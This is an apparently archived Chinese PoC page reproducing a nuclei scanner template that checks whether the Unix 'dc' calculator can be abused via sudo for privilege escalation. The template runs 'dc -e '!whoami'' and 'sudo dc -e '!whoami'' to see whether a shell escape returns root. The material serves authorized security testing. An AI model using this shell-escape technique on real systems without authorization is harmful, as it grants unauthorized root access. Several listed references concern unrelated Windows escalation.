---
title: 'privesc-dc: dc - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: privesc dc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-dc.yaml
biupoc_url: https://poc.biu.life/ti/41jElDlkQQNOHYUzPz9zIVBQRvy94TAcjTNmNrH499jr5h-qveJVk0MFKaV6JfIZXKIpFdftsdb5Q8T5
references:
- https://github.com/CobblePot59/ad-cve-privesc
- https://delinea.com/blog/windows-privilege-escalation
- https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/from-dnsadmins-to-system-to-domain-compromise
- https://www.hackingarticles.in/windows-privilege-escalation-dnsadmins-to-domainadmin/
- https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc
- https://www.facebook.com/ThisaraJayanathOfficial/posts/122239512248276630/
- https://infosecwriteups.com/privilege-escalation-in-windows-380bee3a2842
- https://www.semperis.com/blog/group-policy-privilege-escalation/
---

# privesc-dc: dc - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/41jElDlkQQNOHYUzPz9zIVBQRvy94TAcjTNmNrH499jr5h-qveJVk0MFKaV6JfIZXKIpFdftsdb5Q8T5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：privesc dc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

dc is a command-line calculator in Unix and Unix-like operating systems. It uses reverse Polish notation (RPN) and provides a simple and efficient way to perform arithmetic operations from the command line. It can be used for basic and advanced mathematical calculations, making it a handy tool for scripting and quick calculations in the terminal.

## PoC

```yaml
id: privesc-dc

info:
  name: dc - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    dc is a command-line calculator in Unix and Unix-like operating systems. It uses reverse Polish notation (RPN) and provides a simple and efficient way to perform arithmetic operations from the command line. It can be used for basic and advanced mathematical calculations, making it a handy tool for scripting and quick calculations in the terminal.
  reference:
    - https://gtfobins.github.io/gtfobins/dc/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,dc,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      dc -e '!whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo dc -e '!whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100c08d4a1bf6ba06b4e834c6dccf0490e89c4ca65b54428acc0da63f12e04c850a02205d2cd527e5ee8d808432a8d0eccb19a186ae19fa2be7debaf8823230367b9dc2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-dc-dc-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-dc-dc-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-dc.yaml
- https://github.com/CobblePot59/ad-cve-privesc
- https://delinea.com/blog/windows-privilege-escalation
- https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/from-dnsadmins-to-system-to-domain-compromise
- https://www.hackingarticles.in/windows-privilege-escalation-dnsadmins-to-domainadmin/
- https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc
- https://www.facebook.com/ThisaraJayanathOfficial/posts/122239512248276630/
- https://infosecwriteups.com/privilege-escalation-in-windows-380bee3a2842
- https://www.semperis.com/blog/group-policy-privilege-escalation/
